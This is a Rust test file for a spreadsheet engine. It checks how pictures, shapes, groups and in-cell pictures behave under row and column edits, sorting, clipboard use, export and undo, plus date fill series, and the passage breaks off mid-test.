#[test]
fn row_fit_after_line_deletion_checks_remapped_drawing_placement() {
    use gridcraft_model::{AnchorMode, DrawingFile, DrawingMarker, DrawingPlacement, DrawingRef, LineInfo};
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A6", "input": "=A1"})).unwrap();
    let r = DrawingRef::Image(add_image(&mut s, "B6", AnchorMode::MoveOnly));
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sh.rows.insert(5, LineInfo { size: Some(50.0), ..LineInfo::default() });
    let from = DrawingMarker { col: 1, row: 5, col_off: 0, row_off: 0 };
    sh.drawing_files.insert(r, DrawingFile { anchor: sh.images[0].anchor, placement: DrawingPlacement::OneCell { from, ext: (381_000, 381_000) } });
    s.execute("home.deleteRows", json!({"rows": "1:1"})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    assert_eq!(sh.images[0].anchor.cell.row, 4);
    assert_eq!(sh.row_height(4), sh.default_row_height);
    assert!(!sh.drawing_files.contains_key(&r));
}

/// An absolute object keeps its model cell through an insert or delete, so lines of a different
/// size moving in above it move what the user sees; its fixed source placement then no longer
/// matches. Lines of the same size moving past it leave both in place.
#[test]
fn structural_edit_drops_fixed_placement_only_when_its_drawn_position_moves() {
    use gridcraft_model::{AnchorMode, DrawingFile, DrawingPlacement, DrawingRef, LineInfo};
    for (edit, params, kept) in [
        ("home.deleteRows", json!({"rows": "3:3"}), true),
        ("home.deleteRows", json!({"rows": "2:2"}), false),
        ("home.insertRows", json!({"rows": "3:3"}), false),
        ("home.insertColumns", json!({"cols": "A:A"}), true),
    ] {
        let mut s = s();
        let r = DrawingRef::Image(add_image(&mut s, "B10", AnchorMode::Absolute));
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.rows.insert(1, LineInfo { size: Some(50.0), ..LineInfo::default() });
        let before = sh.anchor_rect(&sh.images[0].anchor);
        let placement = DrawingPlacement::Absolute { pos: (609_600, (before.y * 9525.0) as i64), ext: (381_000, 381_000) };
        sh.drawing_files.insert(r, DrawingFile { anchor: sh.images[0].anchor, placement });
        s.execute(edit, params).unwrap();
        let sh = s.doc().unwrap().wb.sheet(0).unwrap();
        let moved = sh.anchor_rect(&sh.images[0].anchor) != before;
        assert_eq!(moved, !kept, "{edit}: the drawn position");
        assert_eq!(sh.drawing_files.contains_key(&r), kept, "{edit}: the stored placement");
    }
}

#[test]
fn structural_edit_keeps_fixed_placement_despite_row_top_roundoff() {
    use gridcraft_model::{AnchorMode, DrawingFile, DrawingPlacement, DrawingRef, LineInfo};
    let mut s = s();
    let r = DrawingRef::Image(add_image(&mut s, "B7", AnchorMode::Absolute));
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sh.default_row_height = 20.0;
    // The same tiny row height leaves and enters the prefix above B7. Its contribution
    // is added before the large custom height before the deletion, and after it afterward.
    for (row, size) in [(0, 6e-10), (2, 50.3), (6, 6e-10)] {
        sh.rows.insert(row, LineInfo { size: Some(size), ..LineInfo::default() });
    }
    let anchor = sh.images[0].anchor;
    let before = sh.anchor_rect(&anchor);
    let placement = DrawingPlacement::Absolute { pos: (609_600, 1_240_000), ext: (381_000, 381_000) };
    sh.drawing_files.insert(r, DrawingFile { anchor, placement: placement.clone() });
    s.execute("home.deleteRows", json!({"rows": "1:1"})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    let after = sh.anchor_rect(&sh.images[0].anchor);
    assert_ne!(before.y, after.y);
    assert!((before.y - after.y).abs() < 1e-12);
    assert_eq!(sh.drawing_files.get(&r).map(|file| &file.placement), Some(&placement));
}

#[test]
fn structural_edit_compares_fixed_placement_in_whole_emu() {
    use gridcraft_model::{AnchorMode, DrawingFile, DrawingPlacement, DrawingRef, LineInfo};
    for (before_emu, after_emu, kept) in [(0.45, -0.45, true), (0.625, 0.375, false)] {
        let mut s = s();
        let r = DrawingRef::Image(add_image(&mut s, "B7", AnchorMode::Absolute));
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.default_row_height = 20.0;
        for (row, offset) in [(0, before_emu), (6, after_emu)] {
            sh.rows.insert(row, LineInfo { size: Some((20.0 + offset / 9525.0) as f32), ..LineInfo::default() });
        }
        let anchor = sh.images[0].anchor;
        let before = sh.anchor_rect(&anchor).y * 9525.0;
        let placement = DrawingPlacement::Absolute { pos: (609_600, before.round() as i64), ext: (381_000, 381_000) };
        sh.drawing_files.insert(r, DrawingFile { anchor, placement });
        s.execute("home.deleteRows", json!({"rows": "1:1"})).unwrap();
        let sh = s.doc().unwrap().wb.sheet(0).unwrap();
        let after = sh.anchor_rect(&sh.images[0].anchor).y * 9525.0;
        assert!((0.2..1.0).contains(&(before - after)));
        assert_eq!(before.round() == after.round(), kept);
        assert_eq!(sh.drawing_files.contains_key(&r), kept);
    }
}

#[test]
fn structural_edit_drops_fixed_group_placement_when_only_a_member_moves() {
    use gridcraft_model::{AnchorMode, DrawingFile, DrawingPlacement, DrawingRef, LineInfo};
    let mut s = s();
    let first = add_image(&mut s, "B2", AnchorMode::Absolute);
    let second = add_image(&mut s, "B7", AnchorMode::Absolute);
    group_objects(&mut s, vec![DrawingRef::Image(first), DrawingRef::Image(second)]);
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let sh = wb.sheet_mut(0).unwrap();
    // Keep the tall line on import: Mac ignores an automatic row's saved height.
    sh.rows.insert(4, LineInfo { size: Some(48.0), custom: true, ..LineInfo::default() });
    let (mut imported, _) = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(wb).unwrap()).unwrap();
    let sh = imported.sheet_mut(0).unwrap();
    assert_eq!(sh.row_height(4), 48.0);
    let group = &sh.groups[0];
    assert!(sh.source_group(group).is_some());
    let anchor = group.anchor;
    let reference = DrawingRef::Group(group.id);
    let before = sh.anchor_rect(&anchor);
    let member = group.members[1];
    let member_before = sh.drawing_rect(member).unwrap();
    let emu = |px: f64| (px * 9525.0).round() as i64;
    let placement = DrawingPlacement::Absolute { pos: (emu(before.x), emu(before.y)), ext: (emu(before.w), emu(before.h)) };
    sh.drawing_files.insert(reference, DrawingFile { anchor, placement });
    s.doc_mut().unwrap().wb = std::sync::Arc::new(imported);
    s.execute("home.deleteRows", json!({"rows": "5:5"})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    assert_eq!(sh.anchor_rect(&sh.groups[0].anchor), before);
    assert_ne!(sh.drawing_rect(member), Some(member_before));
    assert!(!sh.drawing_files.contains_key(&reference));
    assert!(sh.groups[0].file.as_ref().unwrap().edited);
}

#[test]
fn line_changes_follow_sheet_identity_through_rename_in_the_same_commit() {
    use gridcraft_model::{AnchorMode, DrawingFile, DrawingMarker, DrawingPlacement, DrawingRef, LineInfo};
    let mut s = s();
    let r = DrawingRef::Image(add_image(&mut s, "B5", AnchorMode::MoveOnly));
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    let from = DrawingMarker { col: 1, row: 4, col_off: 0, row_off: 0 };
    sh.drawing_files.insert(r, DrawingFile { anchor: sh.images[0].anchor, placement: DrawingPlacement::OneCell { from, ext: (381_000, 381_000) } });
    crate::cmd::edit(&mut s, |cx| {
        let sh = cx.sheet_mut(0)?;
        sh.name = "Renamed".into();
        sh.rows.insert(4, LineInfo { size: Some(50.0), ..LineInfo::default() });
        Ok(())
    })
    .unwrap();
    assert!(!s.doc().unwrap().wb.sheet(0).unwrap().drawing_files.contains_key(&r));
}

/// Bring Forward / Send Backward and moving a chart change the stacking order the user sees;
/// the imported order must not undo that on save.
#[test]
fn stacking_edits_override_the_source_drawing_order() {
    use gridcraft_model::{AnchorMode, DrawingRef};
    let set_order = |s: &mut Session, order: &[(DrawingRef, usize)]| {
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let sh = wb.sheet_mut(0).unwrap();
        for (i, &(r, n)) in order.iter().enumerate() {
            sh.drawing_order.insert(r, n);
            sh.drawing_names.insert(r, (10 + i, format!("Object {n}")));
        }
    };
    let saved_names = |s: &Session| {
        let (back, _) = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap()).unwrap();
        let sh = back.sheet(0).unwrap().clone();
        let mut refs: Vec<_> = sh.drawing_order.iter().map(|(r, n)| (*n, sh.drawing_names[r].1.clone())).collect();
        refs.sort();
        refs.into_iter().map(|(_, name)| name).collect::<Vec<_>>()
    };
    let mut session = s();
    let first = add_image(&mut session, "B2", AnchorMode::MoveAndSize);
    let second = add_image(&mut session, "D2", AnchorMode::MoveAndSize);
    set_order(&mut session, &[(DrawingRef::Image(first), 1), (DrawingRef::Image(second), 2)]);
    session.execute("arrange.bringForward", json!({"kind": "image", "id": first})).unwrap();
    assert_eq!(saved_names(&session), ["Object 2", "Object 1"], "the image brought forward is saved in front");

    let mut session = s();
    let first = add_image(&mut session, "B2", AnchorMode::MoveAndSize);
    let second = add_image(&mut session, "D2", AnchorMode::MoveAndSize);
    session.execute("insert.shape", json!({"kind": "rectangle", "at": "F2"})).unwrap();
    let shape = session.doc().unwrap().wb.sheet(0).unwrap().shapes[0].id;
    set_order(&mut session, &[(DrawingRef::Image(first), 1), (DrawingRef::Shape(shape), 2), (DrawingRef::Image(second), 3)]);
    session.execute("arrange.bringForward", json!({"kind": "image", "id": first})).unwrap();
    assert_eq!(saved_names(&session), ["Object 3", "Object 2", "Object 1"], "the shape keeps its independent stacking slot");

    let mut session = s();
    session.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    session.execute("insert.chart", json!({"range": "A1:A1", "type": "line", "at": "G2"})).unwrap();
    let image = add_image(&mut session, "B2", AnchorMode::MoveAndSize);
    let chart = session.doc().unwrap().wb.sheet(0).unwrap().charts[0].id;
    set_order(&mut session, &[(DrawingRef::Chart(chart), 1), (DrawingRef::Image(image), 2)]);
    session.execute("chart.move", json!({"chart": chart})).unwrap();
    assert_eq!(saved_names(&session).last().map(String::as_str), Some("Object 1"), "a moved chart is saved in front");
}

#[test]
fn arrange_align_rejects_grouped_members() {
    use gridcraft_model::{AnchorMode, DrawingRef};
    let mut s = s();
    let a = add_image(&mut s, "B2", AnchorMode::MoveAndSize);
    let b = add_image(&mut s, "D4", AnchorMode::MoveAndSize);
    group_objects(&mut s, vec![DrawingRef::Image(a), DrawingRef::Image(b)]);
    let err = s.execute("arrange.align", json!({"kind": "image", "ids": [a, b], "align": "left"})).unwrap_err();
    assert!(err.to_string().contains("in a group"), "{err}");
}

/// Groups `members` on sheet 0 as one group with the anchor of the first image; returns its id.
fn group_objects(s: &mut Session, members: Vec<gridcraft_model::DrawingRef>) -> u32 {
    let d = s.doc_mut().unwrap();
    let wb = std::sync::Arc::make_mut(&mut d.wb);
    let id = wb.next_object_id();
    let sh = wb.sheet_mut(0).unwrap();
    let anchor = sh.images[0].anchor;
    sh.groups.push(gridcraft_model::DrawingGroup {
        id,
        name: format!("Group {id}"),
        anchor,
        child_offset: (0, 0),
        child_extent: (100, 100),
        flip: (false, false),
        rotation: 0,
        member_rotations: Vec::new(),
        members,
        file: None,
    });
    id
}

/// Moving a grouped member past column A or row 1 stops the whole group at the sheet's edge:
/// the other members keep their places relative to it, rather than piling up on the edge.
#[test]
fn moving_a_grouped_member_past_the_sheet_edge_keeps_the_group_together() {
    use gridcraft_model::{AnchorMode, DrawingRef};
    let mut s = s();
    let a = add_image(&mut s, "B3", AnchorMode::MoveAndSize);
    let b = add_image(&mut s, "D3", AnchorMode::MoveAndSize);
    group_objects(&mut s, vec![DrawingRef::Image(a), DrawingRef::Image(b)]);
    let pos = |s: &Session, id: u32| {
        let r = s.doc().unwrap().wb.active().unwrap().drawing_rect(DrawingRef::Image(id)).unwrap();
        (r.x, r.y)
    };
    let (a0, b0) = (pos(&s, a), pos(&s, b));
    // B goes 192 px left and 100 px up: A would land left of column A and both above row 1.
    s.execute("object.move", json!({"kind": "image", "id": b, "at": "A3", "dx": 0, "dy": -100})).unwrap();
    let (a1, b1) = (pos(&s, a), pos(&s, b));
    assert_eq!((a1.0, a1.1, b1.1), (0.0, 0.0, 0.0), "{a1:?} {b1:?}");
    assert_eq!(b1.0 - a1.0, b0.0 - a0.0);
    // Moved back, both are where they started.
    s.execute("object.move", json!({"kind": "image", "id": b, "at": "D3", "dx": 0, "dy": 0})).unwrap();
    assert_eq!((pos(&s, a), pos(&s, b)), (a0, b0));
}

/// After the eraser takes a member out of a group, the group's stored box (from when it was
/// laid out) is wider than its members; that box mustn't stop the rest of the group short of
/// column A.
#[test]
fn a_group_with_an_erased_member_still_reaches_the_sheet_edge() {
    use gridcraft_model::{AnchorMode, DrawingRef};
    let mut s = s();
    let a = add_image(&mut s, "B3", AnchorMode::MoveAndSize);
    let b = add_image(&mut s, "D3", AnchorMode::MoveAndSize);
    group_objects(&mut s, vec![DrawingRef::Image(a), DrawingRef::Image(b)]);
    s.execute("object.delete", json!({"kind": "image", "id": a, "member": true})).unwrap();
    s.execute("object.move", json!({"kind": "image", "id": b, "at": "A1", "dx": 0, "dy": 0})).unwrap();
    let r = s.doc().unwrap().wb.active().unwrap().drawing_rect(DrawingRef::Image(b)).unwrap();
    assert_eq!((r.x, r.y), (0.0, 0.0));
    // Saved and reopened, it's still there, in its group.
    let bytes = crate::io::save_bytes(&s.doc().unwrap().wb, "g.xlsx").unwrap();
    let (back, _) = crate::io::open_bytes("g.xlsx", &bytes).unwrap();
    let sh = back.sheet(0).unwrap();
    let r = sh.drawing_rect(DrawingRef::Image(sh.images[0].id)).unwrap();
    assert_eq!((r.x, r.y, sh.groups.len()), (0.0, 0.0, 1));
    s.execute("edit.undo", json!({})).unwrap();
    let r = s.doc().unwrap().wb.active().unwrap().drawing_rect(DrawingRef::Image(b)).unwrap();
    assert!(r.x > 0.0 && r.y > 0.0, "{r:?}");
}

/// `object.delete` with `member: true` (the eraser on a grouped ink stroke) deletes only that
/// object: the rest of its group stays grouped, and a group left empty goes with it.
#[test]
fn deleting_one_member_of_a_group_leaves_the_rest_grouped() {
    use gridcraft_model::{AnchorMode, DrawingRef};
    let mut s = s();
    let a = add_image(&mut s, "B3", AnchorMode::MoveAndSize);
    let stroke = s.execute("draw.stroke", json!({"points": [[300, 100], [340, 130]]})).unwrap()["shape"].as_u64().unwrap() as u32;
    let other = s.execute("draw.stroke", json!({"points": [[400, 100], [440, 130]]})).unwrap()["shape"].as_u64().unwrap() as u32;
    let inner = group_objects(&mut s, vec![DrawingRef::Shape(stroke)]);
    let outer = group_objects(&mut s, vec![DrawingRef::Image(a), DrawingRef::Group(inner), DrawingRef::Shape(other)]);
    s.execute("object.delete", json!({"kind": "shape", "id": stroke, "member": true})).unwrap();
    {
        let sh = s.doc().unwrap().wb.active().unwrap();
        assert_eq!(sh.shapes.iter().map(|x| x.id).collect::<Vec<_>>(), vec![other]);
        assert_eq!(sh.images.len(), 1);
        assert_eq!(sh.groups.iter().map(|g| g.id).collect::<Vec<_>>(), vec![outer]);
        assert_eq!(sh.groups[0].members, vec![DrawingRef::Image(a), DrawingRef::Shape(other)]);
    }
    s.execute("edit.undo", json!({})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!((sh.shapes.len(), sh.groups.len()), (2, 2));
    assert_eq!(sh.outer_group(DrawingRef::Shape(stroke)), Some(outer));
}

/// A sort moves only objects anchored inside the sorted block on both axes: a picture beside
/// the block (same rows, other columns) stays where it is.
#[test]
fn sort_leaves_objects_outside_the_block_alone() {
    use gridcraft_model::AnchorMode;
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Score"], ["b", 2], ["c", 3], ["a", 1]]})).unwrap();
    let beside = add_image(&mut s, "Z3", AnchorMode::MoveAndSize);
    let inside = add_image(&mut s, "B3", AnchorMode::MoveAndSize);
    s.execute("selection.set", json!({"range": "A1:B4"})).unwrap();
    s.execute("data.sortAscending", json!({"header": true, "column": "A"})).unwrap();
    assert_eq!(image_cell(&s, beside), Some(CellRef::parse("Z3").unwrap()));
    // "c" moved from row 3 to row 4, taking the picture in B3 with it.
    assert_eq!(image_cell(&s, inside), Some(CellRef::parse("B4").unwrap()));
}

/// Inserted pictures default to Excel's "Move but don't size with cells".
#[test]
fn inserted_pictures_move_but_do_not_size() {
    let mut s = s();
    let b64 = crate::io::base64_encode(&tiny_png());
    let id = s.execute("insert.picture", json!({"base64": b64, "at": "C3"})).unwrap()["image"].as_u64().unwrap() as u32;
    let mode = |s: &Session| s.doc().unwrap().wb.active().unwrap().images.iter().find(|i| i.id == id).unwrap().anchor.mode;
    assert_eq!(mode(&s), gridcraft_model::AnchorMode::MoveOnly);
    let b64 = crate::io::base64_encode(&tiny_png());
    let id2 = s.execute("insert.picture", json!({"base64": b64, "mode": "absolute"})).unwrap()["image"].as_u64().unwrap() as u32;
    let m2 = s.doc().unwrap().wb.active().unwrap().images.iter().find(|i| i.id == id2).unwrap().anchor.mode;
    assert_eq!(m2, gridcraft_model::AnchorMode::Absolute);
}

/// `object.setAnchorMode` needs a real object kind.
#[test]
fn set_anchor_mode_rejects_unknown_kind() {
    use gridcraft_model::AnchorMode;
    let mut s = s();
    let id = add_image(&mut s, "A2", AnchorMode::MoveAndSize);
    for kind in [json!(""), json!("widget"), serde_json::Value::Null] {
        assert!(s.execute("object.setAnchorMode", json!({"kind": kind, "id": id, "mode": "absolute"})).is_err());
    }
    let mode = |s: &Session| s.doc().unwrap().wb.active().unwrap().images[0].anchor.mode;
    assert_eq!(mode(&s), AnchorMode::MoveAndSize);
    s.execute("object.setAnchorMode", json!({"kind": "image", "id": id, "mode": "moveOnly"})).unwrap();
    assert_eq!(mode(&s), AnchorMode::MoveOnly);
}

fn original_cell_picture() -> Vec<u8> {
    let image = image::RgbaImage::from_fn(4, 2, |x, _| if x < 2 { image::Rgba([240, 60, 40, 255]) } else { image::Rgba([20, 100, 240, 128]) });
    let mut png = Vec::new();
    image::DynamicImage::ImageRgba8(image).write_to(&mut std::io::Cursor::new(&mut png), image::ImageFormat::Png).unwrap();
    png
}

fn insert_cell_picture(s: &mut Session, at: &str, alt: &str) {
    s.execute("insert.picture", json!({"placement": "cell", "at": at, "base64": crate::io::base64_encode(&original_cell_picture()), "alt": alt}))
        .unwrap();
}

fn cell_picture(s: &Session, at: &str) -> Option<std::sync::Arc<gridcraft_model::CellPicture>> {
    s.doc().unwrap().wb.active().unwrap().cell_pictures.get(&CellRef::parse(at).unwrap()).cloned()
}

#[test]
fn cell_picture_insert_validates_content_preserves_style_and_replaces_with_undo() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "B2", "input": "old"})).unwrap();
    s.execute("home.bold", json!({"range": "B2"})).unwrap();
    for bytes in [b"not an image".as_slice(), b"GIF89a", &original_cell_picture()[..24]] {
        assert!(s.execute("insert.picture", json!({"placement": "cell", "at": "B2", "base64": crate::io::base64_encode(bytes)})).is_err());
        assert_eq!(v(&s, "B2"), Value::from("old"));
    }
    insert_cell_picture(&mut s, "B2", "Original picture");
    assert_eq!(v(&s, "B2"), Value::Error(gridcraft_core::CellError::Value));
    let state = s.execute("cell.get", json!({"cell": "B2"})).unwrap();
    assert_eq!(state["type"], "picture");
    assert_eq!(state["text"], "#VALUE!");
    assert_eq!(state["input"], "");
    assert_eq!(state["picture"]["alt"], "Original picture");
    assert!(state["picture"].get("data").is_none());
    assert_eq!(state["style"]["font"]["bold"], true);
    assert!(s.doc().unwrap().wb.active().unwrap().images.is_empty());
    s.execute("cell.set", json!({"cell": "B2", "input": "=2+3"})).unwrap();
    assert!(cell_picture(&s, "B2").is_none());
    assert_eq!(v(&s, "B2"), Value::Number(5.0));
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(cell_picture(&s, "B2").unwrap().alt, "Original picture");
    s.execute("range.setValues", json!({"range": "B2", "values": [[7]]})).unwrap();
    assert!(cell_picture(&s, "B2").is_none());
    let mut jpeg = Vec::new();
    image::DynamicImage::ImageRgb8(image::RgbImage::from_pixel(2, 1, image::Rgb([60, 80, 100])))
        .write_to(&mut std::io::Cursor::new(&mut jpeg), image::ImageFormat::Jpeg)
        .unwrap();
    s.execute("insert.picture", json!({"placement": "cell", "at": "D2", "base64": crate::io::base64_encode(&jpeg), "mime": "wrong/client-mime"}))
        .unwrap();
    assert_eq!(cell_picture(&s, "D2").unwrap().mime, "image/jpeg");
}

#[test]
fn cell_picture_clipboard_clear_and_structural_edits_keep_complete_payload() {
    let mut s = s();
    insert_cell_picture(&mut s, "B2", "moves with the row");
    let original = cell_picture(&s, "B2").unwrap();
    s.execute("edit.copy", json!({"range": "B2"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "values", "at": "D2"})).unwrap();
    assert!(std::sync::Arc::ptr_eq(&original, &cell_picture(&s, "D2").unwrap()));
    s.execute("home.bold", json!({"range": "C1"})).unwrap();
    s.execute("edit.copy", json!({"range": "C1"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "formats", "at": "D2"})).unwrap();
    assert_eq!(cell_picture(&s, "D2").unwrap().alt, original.alt);
    s.execute("edit.clearFormats", json!({"range": "D2"})).unwrap();
    assert!(cell_picture(&s, "D2").is_some());
    s.execute("edit.clearContents", json!({"range": "D2"})).unwrap();
    assert!(cell_picture(&s, "D2").is_none());
    s.execute("cell.set", json!({"cell": "C1", "input": "3"})).unwrap();
    s.execute("edit.copy", json!({"range": "B2"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "values", "at": "C1", "operation": "add"})).unwrap();
    assert!(cell_picture(&s, "C1").is_none());
    assert_eq!(v(&s, "C1"), Value::Error(gridcraft_core::CellError::Value));
    s.execute("home.insertRows", json!({"rows": "2:2"})).unwrap();
    s.execute("home.insertColumns", json!({"cols": "B:B"})).unwrap();
    assert_eq!(cell_picture(&s, "C3").unwrap().alt, original.alt);
    s.execute("edit.cut", json!({"range": "C3"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Destination"})).unwrap();
    s.execute("edit.paste", json!({"at": "E4"})).unwrap();
    assert_eq!(cell_picture(&s, "E4").unwrap().alt, original.alt);
    assert!(s.doc().unwrap().wb.sheet(0).unwrap().cell(CellRef::parse("C3").unwrap()).is_none());
    s.execute("home.deleteColumns", json!({"cols": "E:E"})).unwrap();
    assert!(cell_picture(&s, "E4").is_none());
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(cell_picture(&s, "E4").unwrap().data, original.data);
}

#[test]
fn cell_picture_follows_sort_filter_and_blocks_formula_spills() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Rank", "Picture"], [2], [1]]})).unwrap();
    insert_cell_picture(&mut s, "B2", "rank two");
    insert_cell_picture(&mut s, "B3", "rank one");
    s.execute("data.sort", json!({"range": "A1:B3", "header": true, "keys": [{"column": "A", "order": "asc"}]})).unwrap();
    assert_eq!(cell_picture(&s, "B2").unwrap().alt, "rank one");
    assert_eq!(cell_picture(&s, "B3").unwrap().alt, "rank two");
    s.execute("selection.set", json!({"range": "A1:B3"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "A", "values": ["1"]})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().is_row_hidden(2));
    assert!(cell_picture(&s, "B3").is_some());
    insert_cell_picture(&mut s, "D2", "spill obstruction");
    s.execute("cell.set", json!({"cell": "D1", "input": "=SEQUENCE(2)"})).unwrap();
    assert_eq!(v(&s, "D1"), Value::Error(gridcraft_core::CellError::Spill));
    s.execute("edit.clearContents", json!({"range": "D2"})).unwrap();
    assert_eq!(v(&s, "D1"), Value::Number(1.0));
    assert_eq!(v(&s, "D2"), Value::Number(2.0));
}

#[test]
fn cell_picture_json_save_retains_content_and_pdf_draws_without_error_text() {
    let mut s = s();
    insert_cell_picture(&mut s, "B2", "original pixels");
    let saved = s.execute("file.saveBytes", json!({"format": "json"})).unwrap();
    s.execute("file.open", json!({"name": "pictures.json", "base64": saved["base64"]})).unwrap();
    assert_eq!(cell_picture(&s, "B2").unwrap().data, original_cell_picture());
    let pdf = s.execute("file.exportPdf", json!({"range": "A1:C3"})).unwrap();
    let data = crate::io::base64_decode(pdf["base64"].as_str().unwrap()).unwrap();
    let pdf_text = String::from_utf8_lossy(&data);
    assert!(pdf_text.contains("/Subtype /Image"));
    assert!(!pdf_text.contains("(#VALUE!) Tj"));
    s.execute("home.hideRows", json!({"rows": "2:2"})).unwrap();
    let pdf = s.execute("file.exportPdf", json!({"range": "A1:C3"})).unwrap();
    let data = crate::io::base64_decode(pdf["base64"].as_str().unwrap()).unwrap();
    assert!(!String::from_utf8_lossy(&data).contains("/Subtype /Image"));
}

#[test]
fn cell_picture_side_map_follows_fill_shift_merge_and_undo() {
    let mut s = s();
    insert_cell_picture(&mut s, "B2", "shared pixels");
    let original = cell_picture(&s, "B2").unwrap();
    s.execute("edit.fillDown", json!({"range": "B2:B4"})).unwrap();
    for at in ["B2", "B3", "B4"] {
        assert!(std::sync::Arc::ptr_eq(&original, &cell_picture(&s, at).unwrap()));
    }
    s.execute("edit.autoFill", json!({"source": "A2", "target": "A2:B2", "mode": "formats"})).unwrap();
    assert!(cell_picture(&s, "B2").is_some());
    s.execute("edit.autoFill", json!({"source": "A3", "target": "A3:B3", "mode": "copy"})).unwrap();
    assert!(cell_picture(&s, "B3").is_none());
    s.execute("home.insertCells", json!({"range": "B2", "shift": "down"})).unwrap();
    assert!(cell_picture(&s, "B2").is_none());
    assert!(cell_picture(&s, "B3").is_some());
    assert!(cell_picture(&s, "B5").is_some());
    s.execute("home.deleteCells", json!({"range": "B3", "shift": "up"})).unwrap();
    assert!(cell_picture(&s, "B3").is_none());
    assert!(cell_picture(&s, "B4").is_some());
    s.execute("home.mergeCells", json!({"range": "A4:B4"})).unwrap();
    assert!(cell_picture(&s, "B4").is_none());
    s.execute("edit.undo", json!({})).unwrap();
    assert!(cell_picture(&s, "B4").is_some());
    s.execute("edit.clearAll", json!({"range": "A1:C5"})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().cell_pictures.is_empty());
    insert_cell_picture(&mut s, "XFD1048576", "grid edge");
    assert!(s.execute("home.insertRows", json!({"rows": "1048576:1048576"})).is_err());
    assert_eq!(cell_picture(&s, "XFD1048576").unwrap().alt, "grid edge");
}

#[test]
fn cell_picture_cut_uses_live_source_after_edit() {
    for clear in [false, true] {
        let mut s = s();
        insert_cell_picture(&mut s, "B2", "original");
        s.execute("edit.cut", json!({"range": "B2"})).unwrap();
        if clear {
            s.execute("edit.clearContents", json!({"range": "B2"})).unwrap();
        } else {
            insert_cell_picture(&mut s, "B2", "replacement");
        }
        s.execute("edit.paste", json!({"at": "D2"})).unwrap();
        assert!(cell_picture(&s, "B2").is_none());
        if clear {
            assert!(cell_picture(&s, "D2").is_none());
            assert_eq!(v(&s, "D2"), Value::Empty);
        } else {
            assert_eq!(cell_picture(&s, "D2").unwrap().alt, "replacement");
            assert_eq!(v(&s, "D2"), Value::Error(gridcraft_core::CellError::Value));
        }
    }
}

fn ymd(y: i64, m: i64, d: i64) -> Value {
    Value::Number(gridcraft_core::date::serial_from_ymd(gridcraft_core::DateSystem::D1900, y, m, d).unwrap())
}

fn series_date(seed: &str, range: &str, unit: &str) -> Session {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": seed})).unwrap();
    s.execute("edit.fillSeries", json!({"range": range, "direction": "columns", "type": "date", "dateUnit": unit})).unwrap();
    s
}

#[test]
fn fill_series_month_clamps_to_month_end() {
    let s = series_date("2026-01-31", "A1:A4", "month");
    assert_eq!(v(&s, "A1"), ymd(2026, 1, 31));
    assert_eq!(v(&s, "A2"), ymd(2026, 2, 28));
    assert_eq!(v(&s, "A3"), ymd(2026, 3, 31));
    assert_eq!(v(&s, "A4"), ymd(2026, 4, 30));
    // Mid-month seeds are untouched.
    let s = series_date("2026-01-15", "A1:A4", "month");
    assert_eq!(v(&s, "A4"), ymd(2026, 4, 15));
}

#[test]
fn fill_series_weekday_out_of_range_step_errors() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "45000"})).unwrap();
    let r = s.execute("edit.fillSeries", json!({"range": "A1:A2", "direction": "columns", "type": "date", "dateUnit": "weekday", "step": 1e12}));
    assert!(r.is_err());
    assert_eq!(v(&s, "A2"), Value::Empty);
}

/// A step of a million weekdays moves whole weeks at a time instead of visiting every day, and
/// lands where counting day by day would.
#[test]
fn fill_series_weekday_large_step_is_arithmetic() {
    let mut s = s();
    // 45005 is Monday 20 March 2023; five weekdays on from a Monday is the next Monday.
    s.execute("cell.set", json!({"cell": "A1", "input": "45005"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "A1:A3", "direction": "columns", "type": "date", "dateUnit": "weekday", "step": 1_000_000}))
        .unwrap();
    assert_eq!(v(&s, "A2"), Value::Number(45005.0 + 1_400_000.0));
    assert_eq!(v(&s, "A3"), Value::Number(45005.0 + 2_800_000.0));
    s.execute("cell.set", json!({"cell": "B1", "input": "45009"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "B1:B3", "direction": "columns", "type": "date", "dateUnit": "weekday", "step": -1})).unwrap();
    // Friday 24 March 2023 back one weekday at a time: Thursday, Wednesday.
    assert_eq!(v(&s, "B2"), Value::Number(45008.0));
    assert_eq!(v(&s, "B3"), Value::Number(45007.0));
}

#[test]
fn fill_series_month_leap_year() {
    let s = series_date("2028-01-31", "A1:A3", "month");
    assert_eq!(v(&s, "A2"), ymd(2028, 2, 29));
